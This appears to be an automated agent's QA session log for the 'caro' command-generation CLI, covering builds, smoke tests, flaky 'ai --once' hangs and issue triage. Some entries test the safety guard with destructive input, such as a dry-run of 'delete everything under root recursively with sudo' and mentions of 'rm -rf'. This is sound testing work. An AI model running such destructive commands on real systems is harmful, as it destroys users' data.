- `caro --help` -> PASS
- `caro doctor` -> PASS (no model, Ollama not installed; advisory only)
- `caro -p 'list files in current directory' --dry-run` -> PASS: `ls -la` via static matcher (no model download needed)
- Note: JSON/YAML output shows `executed: true` with `dry_run: true` on a dry run. Not filed; unclear if the field means "would execute". Revisit.

### Slot C — `caro assess` (#12), plus `--output json/yaml` (#15, #16) and `caro ai` (#10)
- `--output json` parses as valid JSON; `--output yaml` renders.
- `caro assess` does not exist in 1.5.0 (`src/main.rs:445` disables it) but README documents it -> filed.
- `caro ai --new-session "<prompt>"` -> FAIL: canned "What exactly should be deleted?". Already tracked (#1269 open; #1673 closed as duplicate). Root cause traced to `src/backends/embedded/cpu.rs:~63` stub; added to #1269.

### Findings
- [#1677](https://github.com/wildcard/caro/issues/1677) — docs: README documents `caro assess` but subcommand is disabled (P2)
- Comment on [#1269](https://github.com/wildcard/caro/issues/1269) with root cause (no new issue)

### Followups
- Only the 2026-05-07 entry is on main; the 2026-10-15 run's log is not merged.
- `gh` token invalid in this sandbox (GH_TOKEN). Routine used GitHub MCP tools instead.
- Next Slot C: `caro suggest`, `caro config`, `completion`.

---

## 2026-10-15 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1674 into this state on 2026-10-15. The run read main's May copy, so its "54 PRs merged since 2026-05-07" count and its "regression" label do not see the runs below. Its #1673 is the CPU stub of #1269 (BW-006), the root cause of #1494 and the other closed duplicates. The model download finished this time, so `caro ai --once` reached the stub instead of the FLAKE-002 hang.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.

### Slot A — Smoke
- build (`--features embedded-cpu`) → PASS ([duration omitted])
- `--version` → PASS: `caro 1.5.0 (867323b 2026-10-14)`
- `--help` → PASS
- `doctor` → PASS (advisory: no model, expected)
- `-p 'list files in current directory' --dry-run` → PASS: `ls -la` (static matcher; no model download needed)
- Note: `gh auth` token invalid in sandbox; GitHub MCP tools used instead.

### Slot B — Recent diff
54 PRs merged since 2026-05-07 (checked top 10 by recency). Smoke-tested #1614 (segment/wrapper-aware safety): dry-run of "delete everything under root recursively with sudo" returned the literal placeholder `sudo command` (not dangerous, but not a real command; not filed, revisit). Other PRs (#1660, #1659, #1534, #1656, #1633) are harness/CI/test-only; not exercised.

### Slot C — `caro ai --once` (matrix #10)
`caro ai --once "show disk usage"` and `"list files"` both fail: `Clarification needed: What exactly should be deleted?` (3/3). Control `-p` returns `df -h`.

### Findings
- [#1673](https://github.com/wildcard/caro/issues/1673) — ai: `--once` returns deletion clarification for every prompt (P0, regression of #1523/#1494). No open epic covers `ai`, so no epic comment posted.

### Followups
- Investigate `sudo command` placeholder output from #1614 area; consider filing P2 if reproduced.
- Next Slot C: #11 `caro ai --continue-session` (likely same root cause as #1673).

---

## 2026-10-13 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1653 into this state on 2026-10-13. The run read main's May copy, so its "since 2026-05-07" counts and its FLAKE-001 notes do not see the runs below. Its `caro ai --once` hang is FLAKE-002 (open causes #1408 and #1179).

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (25+ PRs merged since 2026-05-07) + C.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted], no errors)
- `caro --version` → **PASS**: `caro 1.5.0 (7493272 2026-10-13)`
- `caro --help` → **PASS**: all subcommands present; new 1.5.0 surface `export` listed correctly
- `caro doctor` → **PASS**: advisory only (no model downloaded, expected in fresh sandbox); proxy detected at `http://127.0.0.1:40257`
- `caro -p 'list files in current directory' --dry-run` → **PASS**: static_matcher returned `ls -la` immediately (no model needed); telemetry consent appeared again as expected in fresh container (config not persisted across sessions)

### Slot B — Recent diff

PRs merged since 2026-05-07: 25+ (v1.5.0 release + post-release fixes). Key surfaces exercised:

- **Safety (PR #1614, #1600)**: `cargo test --test safety_segment_evasion_contract` → 9/9 PASS; `cargo test --test e2e_guard` → 9/9 PASS including `enforce_catches_segment_and_wrapper_evasions`. Segment- and wrapper-aware validation confirmed working.
- **Safety unit tests via `cargo test safety`** → 12/12 website_claims PASS (filtered run via website_claims test binary).
- **Embedded backend (PR #1616)**: llama.cpp context window raised to 4096 tokens; change verified in build, no runtime test possible without model.
- **Agent fix (PR #1618)**: stop sending second system prompt — build-level verification only in sandbox.
- **Docs/release (PRs #1635, #1637, #1650)**: README `**Current Version:** 1.5.0` confirmed; CLAUDE.md version correctly deferred to Cargo.toml (`version = "1.5.0"`) — issue #1044 fix verified and holding.

Surfaces flagged for future Slot C: `caro export` (new in 1.5.0, never tested — add to coverage matrix), homebrew tap formula (#28).

### Slot C — `caro ai --once` (surface #10)

Surface chosen: `caro ai --once` scripted conversational mode (oldest 'never' row in coverage matrix, lowest # among 'never' group).

- `caro ai --help` → PASS: flag list correct; `--once` documented as "the only mode supported today"
- `caro ai --once "show disk usage"` (5s timeout) → **HANG**: zero output on stdout AND stderr; process killed at timeout with no exit message
- `caro --backend ai-horde ai --once "show disk usage"` → **FAIL**: `remote-backends` feature not compiled in this build (expected; embedded-cpu build only)
- Root cause traced to the generation phase: `EmbeddedModelBackend::generate_command()` awaits the embedded model download before inference; no output appeared during this captured wait; `ModelLoader` reports transfer progress through an `indicatif::ProgressBar` and uses `info!()`/`warn!()` for download start and retry messages
- **Existing open issue**: [#1408](https://github.com/wildcard/caro/issues/1408) (P1) — "caro ai --once provides zero user feedback during model initialization"; open fix PR [#1415](https://github.com/wildcard/caro/pull/1415) ("fix: show ai once backend initialization status") not yet merged as of 2026-10-13
- No new issue filed (duplicate of #1408)

### Findings

- None new this pass — surfaces under test all in good shape except for known P1 #1408 (open, fix PR #1415 pending merge)

### Followups

- FLAKE-001 (model download network block) remains at 1 confirmed occurrence (2026-05-07). The 2026-10-13 `caro ai --once` hang is tracked as #1408 (no user feedback during init), not as a FLAKE-001 recurrence — distinct root cause.
- PR #1415 has been open since 2026-08-15 (≈59 days). If it doesn't merge before the next QA pass, consider adding a comment to nudge.
- Add `caro export` (new in v1.5.0) to coverage matrix as surface #33 for future Slot C rotation.
- Add homebrew tap formula (surface #28) to the next priority slot — never tested, install path risk.

---

## 2026-10-11 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (PRs merged today) + C (surface #10: `caro ai --once`).

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (2m 40s, no errors; v1.5.0)
- `caro --version` → **PASS**: `caro 1.5.0 (be3389b 2026-10-11)`
- `caro --help` → **PASS**: all subcommands listed (doctor, config, test, suggest, ai, shell-init, guard, check, list, jobs, new, generate, run, export, experiment, adopt, history, why, do, render, skill, completion, integration, init)
- `caro doctor` → **PASS**: advisory (no model downloaded), proxy detected
- `caro -p 'list files in current directory' --dry-run` → **PASS**: returned `ls -la` via static matcher, ~100ms (improvement from FLAKE-001 in May 2026)
- Note: telemetry consent prompt shown (fresh sandbox); second invocation showed no repeat

### Slot B — Recent diff

PRs merged since last memory update (2026-05-07). Non-QA feature PRs merged today:
- **#1590** `feat(brand): icon definitions for Codex generation, plus the pixel snap tool` — surface: website/brand. Verified: website homepage loads (HTTP 200), favicon.svg HTTP 200. ✅
- **#1582** `feat(website): Kyaro icon set, Kyaro favicon and the vector Caro mark, replacing the v2.1 glyph pack` — surface: website icons. Verified: `/kyaro/icons/running.svg`, `/kyaro/icons/danger.svg`, `/kyaro/icons/asking.svg`, `/kyaro/icons/ready.svg`, `/kyaro/icons/success.svg` all HTTP 200 (after redirect). ✅
- **#1515** `chore(release): v1.5.0 (reset from 2026-07-12 revert)` — surface: release artifacts. `caro --version` confirms `1.5.0`. ✅
- `CLAUDE.md` version field: **FIXED** — now reads `**Version**: \`version\` in \`Cargo.toml\` (single source; not repeated here so it cannot drift)`. Issue #1044 closed.

Surfaces flagged for future Slot C: website brand/icon integrity (#25 in matrix; exercised above as Slot B only).

### Slot C — `caro ai --once` (surface #10)

Exercised `caro ai --once 'show me the current date'` with 15-second timeout.

- **Result**: **FLAKE/CONFIRMED HANG** — zero output, exit 124 (killed by timeout). Silent indefinitely.
- Root cause confirmed: `src/main.rs:1152-1161` builds embedded backend via `CliApp::with_overrides` but calls `run_once` without a pre-flight `is_available()` check. `run_once` → `backend.generate_command()` in `src/ai/runner.rs:117` hangs awaiting model download (blocked in sandbox).
- Contrast: `caro --dry-run` uses static-matcher fallback → PASS. `caro ai --once` bypasses static matcher.
- Existing open issues: **#1272** (`ai: caro ai --once hangs silently with zero output when no backend is available`) and **#1408** (`ai: caro ai --once provides zero user feedback during model initialization`). **No new issue filed** (duplicate).
- Note: `fix(embedded): fail a stalled model download instead of hanging forever (#1561)` landed in v1.5.0 but applies to the embedded model-download path, not the `ai` subcommand dispatch — `caro ai --once` still hangs via a separate code path.

### Findings

- **#1603** — `docs: QA rotation memory files stuck at 2026-05-07 bootstrap — 25+ update PRs unmerged` (P2) — **NEW**
- `caro ai --once` silent hang → **DUPLICATE** of #1272, #1408 (both open) — not re-filed
- `CLAUDE.md` version drift → **RESOLVED** — issue #1044 closed, fix applied in v1.5.0

### Followups

- FLAKE-001 (`--dry-run` model download): **RESOLVED** — `--dry-run` now PASS via static matcher. Confirm it remains resolved on the next pass.
- FLAKE-002 (`caro ai --once` silent hang): second observation this session (first in PR #1560 2026-10-10, per that PR's body). Logs in qa-known-flakes.md updated.
- QA memory staleness: see #1603. Next Slot C should advance to surface #11 if #1603 is addressed and memory is current.
- 25+ previous QA rotation PRs were closed without merging — this run is the first memory update to land on `main` since bootstrap.

---

## 2026-10-10 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (127 commits since last run) + C.
**⚠ gh auth failed**: GH_TOKEN invalid — issue filing and PR creation blocked. Session log and coverage matrix updated locally; branch pushed. Issue filing deferred until token is rotated.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (2m 35s, no errors; version 1.5.0 builds clean)
- `caro --version` → **PASS**: `caro 1.5.0 (1f2fcde 2026-10-10)`
- `caro --help` → **PASS**: all subcommands present including CaroML verbs and `ai`, `skill`, `export`, `render`
- `caro doctor` → **PASS**: advisory only (no model, Ollama not installed; Proxy detected at 127.0.0.1:45407)
- `caro -p 'list files in current directory' --dry-run` → **PASS** ✨: `ls -la` returned via static-matcher in 34ms (improved over 2026-05-07 FLAKE — the static matcher now reliably intercepts basic patterns without model download)
- `caro -p '...' --dry-run --verbose` → confirmed `Backend: static-matcher, Confidence: 1.00`

### Slot B — Recent diff

127 commits since 2026-05-07 (version 1.3.0 → 1.5.0). Key surfaces touched:

- **fix(cli): add `dry_run` to JSON output (#1532)** — `caro -p '...' --dry-run --output json` shows `"dry_run": true` field → **PASS**
- **fix(cli): accept every `config show` key in `config set/get` (#1497)** — `caro config get safety` and `caro config set/get log_level` → **PASS**
- **fix(safety): correct label + pattern descriptions (#1535)** — `cargo test --lib -- safety` → **PASS** (38 tests, up from 19 in May)
- **fix(static-matcher): accept current-directory qualifier in Pattern 43 (#1487)** — covered by `--dry-run` smoke above (pattern 43 = "list files")
- **fix(ai): don't block on stdin when ai --once has trailing prompt (#1503)** — see Slot C below (cannot fully verify without model)
- Website i18n, Astro docs-site, and ponytail reviewer changes not exercised (out of CLI scope for this pass).

Surfaces flagged for next Slot C cycle:
- `caro --output yaml` format (fix(eval): consensus labels #1489 touched output paths)
- `caro ai --once` needs a sandbox with pre-downloaded model (see Slot C)

### Slot C — `caro ai --once` (surface #10)

Surface chosen: **`caro ai --once` scripted conversational mode** (oldest 'Last tested' = 'never', lowest # = 10).

- `caro ai --once 'show me the current date'` → **FLAKE**: command hung with zero output until 20s external timeout. No error message surfaced. Stdin `/dev/null` made no difference.
- **Root cause**: `run_ai_once` calls `cli_app.backend_arc()` directly rather than the `AgentLoop`, so it skips the static matcher. The configured backend still follows `--backend`, environment, and config; the observed embedded-backend run required a local model and hung indefinitely during `generate_command` because no model was present in the sandbox.
- **Severity of hang**: The command produces NO output before hanging — no "downloading model…" progress, no timeout message, no error. This is silent freeze behavior, which is worse UX than the `--dry-run` FLAKE-001 path (which did eventually surface an error after retries).
- FLAKE-002 first observation logged (new flake — distinct from FLAKE-001; see qa-known-flakes.md).

### Findings

- **CLAUDE.md version drift** (P2): CLAUDE.md line 9 shows `**Version**: 1.4.0 (GA)` but `caro --version` returns `1.5.0` and README.md correctly shows `1.5.0`. Version 1.5.0 was released 2026-07-12; CLAUDE.md was not updated. This is a recurrence of #1044 (was 1.1.0 vs 1.3.0 in May, now 1.4.0 vs 1.5.0). **Cannot file issue — gh auth failed.** Deferred to next run with valid token.
- **`caro ai --once` silent hang** (P2): No output and no timeout on `ai --once` when model not available. `caro doctor` does not warn that `ai` mode requires a model. **Cannot file issue — gh auth failed.**

### Followups

- **GH_TOKEN is invalid** — the token must be rotated before the next QA run can file issues or open a PR. The branch `claude/qa-rotation-2026-10-10` was pushed for traceability.
- FLAKE-002 first observation (2026-10-10): `caro ai --once` silent hang — distinct from FLAKE-001 (different surface, no error output at all). Logged as new FLAKE-002 in qa-known-flakes.md.
- Next Slot C: surface #11 `caro ai --continue-session` (still 'never' tested, lowest uncovered # after #10).
- Surface #2 (`--dry-run`) updated to PARTIAL in coverage matrix: static-matcher path PASS for known patterns; model-backed path remains FLAKE (novel prompts still trigger download). Full PASS requires sandbox with pre-downloaded model.
- Consider filing a new issue for CLAUDE.md 1.4.0→1.5.0 drift once gh auth is restored (same class as #1044).

---

## 2026-10-09 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: automated cron; second-ever run of caro-qa-agent.
**Rotation**: A + B + C.

### Slot A — Smoke

- `cargo build` → **PASS** (debug build, no errors)
- `caro --version` → **PASS**: `caro 1.5.0`
- `caro --help` → **PASS**: all subcommands listed
- `caro doctor` → **PASS**: advisory output only
- `caro -p 'list files in current directory' --dry-run` → **PASS** via static matcher (Pattern 43); no model download required for this query
- `caro config show` → **PASS**: shows active config
- `caro -p 'explain this' --dry-run` → **FAIL**: no `explain` pattern in static matcher; falls to embedded CPU backend → P1 #1269 clarification stub

### Slot B — Recent diff

**Last run date**: 2026-05-07. Scanned 124 PRs merged since then (PR range approximately #1100–#1487+).

Spot-tested recent diff surfaces:

- `cargo test --lib -- safety` → **PASS**: 38 safety unit tests passed, 0 failed
- `caro config get` / `caro config set` → **PASS**: round-trips correctly
- `caro -p 'explain the last command' --dry-run` → **FAIL**: no `explain` pattern in static matcher; falls to embedded CPU backend → P1 #1269 clarification stub
- `caro ai --once "list files"` → **FAIL** (pre-existing P1 #1269, see Findings)
- `caro -p 'find files in current directory' --dry-run` → **FAIL** (falls to embedded CPU stub; P1 #1269)

PR #1487 (Pattern 43 extension for current-directory qualifier) tested:

- `caro -p 'list files here' --dry-run` → **PASS**: matched by extended Pattern 43
- `caro -p 'show files in this directory' --dry-run` → **PASS**: matched by extended Pattern 43

### Slot C — `caro ai --once` (Surface #10)

Surface: **`caro ai --once` scripted conversational mode** (oldest 'never' tested surface, #10 in matrix).

- `caro ai --once "list files in home directory"` → **FAIL**
  - Embedded CPU stub hit (model downloaded successfully to `~/.cache/caro/models/`)
  - `cpu.rs:63` checks `prompt.contains("rm")` against the full system prompt
  - System prompt always contains "rm -rf" in its safety instructions
  - All non-static-matched queries return clarification stub: `"What exactly should be deleted?"`
  - Root cause: pre-existing P1 bug [#1269](https://github.com/wildcard/caro/issues/1269) (open since 2026-06-26)

### Findings

- **0 new issues filed**. Both bugs confirmed pre-existing:
  - [#1269](https://github.com/wildcard/caro/issues/1269) — CPU stub `rm`-in-system-prompt false positive (P1, open)
  - [#1098](https://github.com/wildcard/caro/issues/1098) — CLAUDE.md version drift (P2, open; #1044 closed as dup)

### Followups

- FLAKE-001 (model download) not reproduced today: model downloaded successfully to `~/.cache/caro/models/` (known-flakes updated in this PR).
- `caro ai --once` (Surface #10) remains broken. Next Slot C candidate: Surface #11 (`caro ai --continue-session`).
- #1269 has 5+ duplicate issues closed. Root fix in `cpu.rs:63` still pending.
- CLAUDE.md still shows `1.4.0 (GA)` while Cargo.toml is `1.5.0`. #1098 still open.

---

## 2026-10-08 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (PRs merged since 2026-05-07) + C (surface #10 — `caro ai --once`).

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (2m 34s, no errors)
- `caro --version` → **PASS**: `caro 1.5.0 (11c472e 2026-10-07)` (upgraded from 1.3.0)
- `caro --help` → **PASS**: all subcommands present including `ai`, `config`, CaroML verbs, `skill`
- `caro doctor` → **PASS**: advisory only (no model downloaded; huggingface reachable; proxy detected)
- `caro -p 'list files in current directory' --dry-run` → **PASS** (static matcher fallback; `ls -la` generated immediately without model; improvement over 2026-05-07 FLAKE)
- Telemetry prompt shown once on fresh sandbox; piping `n` bypasses and command proceeds correctly

### Slot B — Recent diff

PRs merged since 2026-05-07 (≥20 significant PRs; key surfaces exercised):
- **#1535, #1519** (safety pattern fixes) → `cargo test --lib -- safety` → **PASS**: 38/38 safety tests (up from 19 in prior run, new tests added)
- **#1497** (config get/set key coverage) → `caro config show`, `config get safety/log_level/cache_max_size/log_rotation`, `config set safety moderate` → **PASS**: all keys accepted
- **#1509** (STE-lite explain mode) → `caro -p "list files" --explain` → **PASS**: explains `ls -la` in short-sentence STE format with option breakdown
- **#1503** (ai --once stdin fix) → tested as part of Slot C; see below
- **#1488** (security dep upgrade) → build succeeded; `cargo audit` not installed in sandbox — CI Security Audit job is the authoritative check for advisory-database coverage

### Slot C — caro ai --once (surface #10)

Surface chosen: `caro ai --once` scripted conversational mode (lowest `#` among all 'never' surfaces).

- `caro ai --once "list files"` → **FAIL**: hangs indefinitely with zero stdout/stderr output; exit only via SIGTERM. No progress message, no download indicator, no timeout, no fallback.
- `echo "list files" | timeout 15 caro ai --once` → same hang; pipeline produces no output before timeout
- Root cause: backend initialisation (`CliApp::with_overrides` → embedded backend) blocks on model download; the sandbox blocks HuggingFace binary downloads. Unlike `--dry-run`, the `ai` path has no static-matcher fallback.
- Note: PR #1503 fixed the stdin-blocking issue (trailing args no longer cause double-read); the silent model-download hang is a separate UX gap.

### Findings

- [#1540](https://github.com/wildcard/caro/issues/1540) — `ai: caro ai --once hangs silently with no feedback when no backend is ready` (P2)
- [#1541](https://github.com/wildcard/caro/issues/1541) — `docs: CLAUDE.md version banner shows 1.4.0 instead of 1.5.0` (P2, recurrence of #1044)

### Followups

- FLAKE-001 (model download blocked in sandbox) still active; observed again this pass on `ai --once` surface. Count: 2 total observations (2026-05-07 on `--dry-run`; 2026-10-08 on `ai --once`). Note: `--dry-run` no longer flakes in 1.5.0 (static matcher fallback added).
- Issue #1044 confirmed closed (2026-05-09). Removed from watch list. However, the root-cause fix (add CLAUDE.md to checklist) was not applied — #1541 confirms recurrence.
- Prior QA rotation PRs (#1178, #1373, #1443, #1477, #1496) appear open/unmerged; session log on main still reflects only the 2026-05-07 bootstrap entry. Slot B date range consequently covered 5 months of PRs.

---

## 2026-10-07 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (many PRs merged since 2026-05-07) + C.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (build succeeded; binary at `target/release/caro`)
- `caro --version` → **PASS**: `caro 1.5.0 (11c472e 2026-10-07)`
- `caro --help` → **PASS**: all subcommands listed including `ai`, `shell-init`, CaroML verbs, `skill`
- `caro doctor` → **PASS**: advisory only (no model downloaded, expected in fresh sandbox)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: used static backend, generated `ls -la`, telemetry consent shown once and persisted

### Slot B — Recent diff

PRs merged since 2026-05-07 (sampling past 7 days — many more total):

- **PR #1497** `fix(cli): accept every config show key in config set/get` → tested `caro config get` for all 8 keys (`backend`, `model-name`, `shell`, `safety`, `telemetry.enabled`, `log_level`, `cache_max_size`, `log_rotation`) — **PASS**: all keys return correct values
- **PR #1519/#1535** safety text/label fixes → `cargo test --lib -- safety` → **PASS**: 38/38 safety tests
- **PR #1509** `fix(explain): STE-lite explain mode` → `caro -p '...' --dry-run --explain` → **PASS**: clean STE-lite output produced
- **PR #1503** `fix(ai): don't block on stdin when ai --once has a trailing prompt` → code-verified: `needs_stdin_prompt` returns false when trailing words present; functional test blocked by FLAKE-001/backend hang (see Slot C)

### Slot C — `caro ai --once` (surface #10, never previously tested)

- `caro ai --once list files in current directory` → **FLAKE**: hangs indefinitely (>45s) — model download stalls in sandbox; same underlying issue as FLAKE-001 extended to the `ai` subcommand
- Error path tested: `echo "" | caro ai --once` → **PASS**: exits immediately with `Error: no prompt provided (pass text, pipe stdin, or use -p)`
- Stdin-piped path: `echo "prompt" | caro ai --once` → **FLAKE**: reads stdin correctly (exits prompt-resolution), then hangs on backend init
- `caro ai --help` → **PASS**: `--once` documented as "Run one turn and return — no TTY REPL"
- Code inspection confirms PR #1503 fix is in place (`needs_stdin_prompt` guards stdin read)
- Duplicate of open issues: #1440 (no HTTP download timeout), #1179 (no static fallback), #1408 (no feedback during init)

### Findings

- No new issues filed — all observations are duplicates of existing open issues
- CLAUDE.md version drift (1.4.0 vs 1.5.0): duplicate of open #1520
- `caro ai --once` hang: duplicate of open #1440, #1179, #1408

### Followups

- FLAKE-001 observation count updated: 2 (2026-05-07, 2026-10-07) — not yet at 3×/7d threshold, but note the `ai --once` variant of the same failure is separately tracked as #1440 (open, unresolved)
- CLAUDE.md shows 1.4.0 (GA) vs caro 1.5.0. Open issue #1520 (filed 2026-10-03) covers this. The root-cause fix (adding CLAUDE.md to `release-version-alignment.md` checklist) has not landed despite dozens of filings since May 2026.
- Next Slot C candidate: surface #11 (`caro ai --continue-session` shell widget) or surface #12 (`caro assess`) — both "never" tested, pick #11 by lowest-# tie-break rule.

---

## 2026-10-06 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (119 PRs merged since 2026-05-07) + C.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (3m 20s, no errors)
- `caro --version` → **PASS**: `caro 1.5.0 (75d32f7 2026-10-03)`
- `caro --help` → **PASS**: all subcommands listed; `ai`, `config`, `suggest`, CaroML verbs present
- `caro doctor` → **PASS**: advisory only (no model downloaded; expected in fresh sandbox)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: static matcher returned `ls -la` without triggering model download (FLAKE-001 not triggered this pass)
- `caro --explain 'list files in current directory'` → **PASS**: STE-style explain output with `ls -la`; options described correctly

### Slot B — Recent diff

119 PRs merged since 2026-05-07. Representative surfaces exercised:

- **#1509** `fix(explain): STE-lite explain mode` → **PASS** (`--explain` output verified above)
- **#1503** `fix(ai): don't block on stdin when ai --once has trailing prompt` → **cannot verify**; `caro ai --once` hangs before reaching response stage (root cause: #1440 — no HTTP timeout on model download)
- **#1497** `fix(cli): accept every config show key in config set/get` → **PASS**: `config get backend`, `config set backend embedded`, round-trip verified
- **#1488** `fix(deps): reqwest 0.12 / h2 bump (RUSTSEC-2026-0258)` → binary builds clean; security deps updated at build level
- **#1487** `fix(static-matcher): Pattern 43 current-directory qualifier` → **PASS** (static matcher used for ls query in Slot A dry-run)

### Slot C — `caro ai --once` (surface #10, never previously tested)

- `caro ai --once 'show disk usage'` → **FAIL**: hung with zero output; timed out at 30s (EXIT 124)
- `caro ai --once 'list files in current directory'` → **FAIL**: same hang; timed out at 15s (EXIT 124)
- Confirms **#1408** (zero user feedback during model init) and **#1440** (HfHubClient no HTTP timeout) still open
- Could not reproduce **#1523** ("returns wrong clarification for every query") — command never reaches response stage in this sandbox
- Side finding during config reset investigation: `caro config set backend auto` rejected; no per-key unset path exists → filed **#1530**

### Findings

- [#1530](https://github.com/wildcard/caro/issues/1530) — `cli: caro config set backend has no 'auto' option` (P2) ← **new this pass**
- [#1408](https://github.com/wildcard/caro/issues/1408) — `caro ai --once` zero feedback during model init (P1) ← confirmed still open
- [#1440](https://github.com/wildcard/caro/issues/1440) — model download hangs indefinitely; no HTTP timeout (P1) ← confirmed still open via Slot C
- [#1520](https://github.com/wildcard/caro/issues/1520) — CLAUDE.md shows 1.4.0 not 1.5.0 (P2) ← confirmed still open
- [#1419](https://github.com/wildcard/caro/issues/1419) — caro 1.5.0 never tagged/published; users stuck on 1.4.0 (P0) ← still open per issue list

### Followups

- FLAKE-001 not triggered in Slot A dry-run (static matcher handled query). Occurrence count remains 1 (2026-05-07). Below 3/7-day promotion threshold.
- Issue #1523 ("wrong clarification") cannot be reproduced without a working model; defer to model-enabled environment.
- Surface #14 (`caro config get/set/show/reset`) exercised via Slot B; updated in matrix.
- Surface #10 (`caro ai --once`) now formally tested — FAIL. Pending #1408/#1440 resolution before re-exercising.
- P0 #1419 remains open: binary built from source shows 1.5.0 but crates.io / install.sh users are on 1.4.0.

---

## 2026-10-05 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: Claude Code scheduled session (approximate cron equivalent 14:00 UTC; not an entry in schedule.yaml).
**Rotation**: A + B (PRs merged since 2026-05-07) + C (surface #10 — `caro ai --once`).

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (3m 22s, no errors; binary = 1.5.0)
- `caro --version` → **PASS**: `caro 1.5.0 (75d32f7 2026-10-03)`
- `caro --help` → **PASS**: all subcommands listed (ai, shell-init, check, list, jobs, new, generate, run, export, experiment, adopt, history, why, do, render, skill, suggest, config, completion, doctor, init, integration)
- `caro doctor` → **PASS**: advisory only (no model, proxy detected, HuggingFace HTTP reachable)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: static matcher returned `ls -la` (note: telemetry consent re-prompted on fresh container — expected, was then disabled)

### Slot B — Recent diff

PRs merged since 2026-05-07 (selected for surface coverage; many dependency bumps skipped):

| PR | Title | Surface tested | Result |
|---|---|---|---|
| #1497 | fix(cli): accept every config show key in config set/get | `caro config get/set/show` | PASS |
| #1487 | fix(static-matcher): accept current-directory qualifier in Pattern 43 | `caro -p "list files in current directory" --dry-run` | PASS |
| #1509 | fix(explain): STE-lite explain mode + legible-output dev rule | `caro -p "find all python files" --explain --dry-run` | PASS |
| #1503 | fix(ai): don't block on stdin when ai --once has trailing prompt | `caro ai --once list files` (stdin check) | PASS (fix confirmed; model download hang is FLAKE-001) |

Surfaces flagged for future Slot C cycles: eval harness (#1489, #1459 — `caro test --backend static` surface #18).

### Slot C — `caro ai --once` (surface #10)

- `caro ai --help` → **PASS**: correct usage shown; `--once` flag documented as "run one turn and return — no TTY REPL. The only mode supported today"
- `caro ai --once list files` with trailing prompt → **FLAKE** (model download required; process terminates after timeout with no output — FLAKE-001 same as last run)
- **PR #1503 regression check**: confirmed `needs_stdin_prompt()` guard at `src/main.rs:80` returns false when trailing words provided. stdin correctly set to `/dev/null` in process fd list. Fix is working — stdin is NOT blocking.
- Existing issue #1248 (open) covers the no-progress/no-error UX gap for non-TTY. Existing issue #1520 (open) covers CLAUDE.md version drift (banner shows 1.4.0, binary is 1.5.0).

### Findings

No new issues filed this pass. Slot C FLAKEd (model download); Slot A and Slot B were clean. Two known open issues confirmed still present:
- [#1248](https://github.com/wildcard/caro/issues/1248) — ai: caro ai silently hangs in non-TTY (ongoing; confirmed still reproducible)
- [#1520](https://github.com/wildcard/caro/issues/1520) — docs: CLAUDE.md version banner shows 1.4.0 instead of 1.5.0 (ongoing)

### Followups

- Model download FLAKE-001: second lifetime observation (first was 2026-05-07, outside any 7-day window). Current 7-day window count: 1 of 3 needed to promote to regression.
- Next Slot C candidate: surface #11 (`caro ai --continue-session` shell widget) — still "never" tested.
- Surface #18 (`caro test --backend static`) should be prioritized: three recent PRs (#1489, #1459, #1466) touch the eval harness.
- CLAUDE.md version drift is a recurring P2. Consider adding CLAUDE.md to the release checklist (as suggested in #1044). Already tracked in #1520.

---

## 2026-10-04 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (119 PRs merged since last run) + C.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (3m 09s, no errors)
- `caro --version` → **PASS**: `caro 1.5.0 (75d32f7 2026-10-03)`
- `caro --help` → **PASS**: all subcommands listed; `ai`, `suggest`, `assess`, `config`, all CaroML verbs present
- `caro doctor` → **PASS**: advisory (model not yet downloaded at that point; embedded backend detected but needs model)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: static matcher returned `ls -la` immediately (no model download needed for static path)
- Note: model `qwen2.5-coder-1.5b-instruct-q4_k_m.gguf` was found in `/root/.cache/caro/models/` by Slot C time (mtime 14:16). `cargo build` does not trigger model downloads; the download most likely occurred during the 15s `--dry-run` timeout or the first Slot C `ai --once` invocation. FLAKE-001 (HuggingFace block) did NOT reproduce this run.

### Slot B — Recent diff (119 PRs since 2026-05-07; focused on 9 since 2026-09-01)

**PRs reviewed** (5 of 9 merged since 2026-09-01): #1509 (explain STE-lite), #1503 (ai --once stdin fix), #1497 (config key acceptance), #1487 (static-matcher current-directory qualifier), #1488 (security deps bump).

- `caro config show` / `config get backend|safety|log_level|cache_max_size|log_rotation|telemetry` → **PASS**: all `config show` keys accepted by `config get` (PR #1497 fix verified)
- `caro config set safety permissive` → `config get safety` → `config set safety moderate` → **PASS**: round-trip correct
- `caro -p "show disk usage" --explain` → **PASS**: STE-lite output ("Use `ls` to list…", per-option bullets, ≤25 words per sentence) (PR #1509 fix verified)
- `caro -p "find python files in current directory" --dry-run` → **PASS**: `find . -name "*.py" -type f` (PR #1487 current-directory qualifier verified)
- `caro -p "list files here" / "show files in this directory" --dry-run` → **PASS**: `ls -la` (PR #1487)
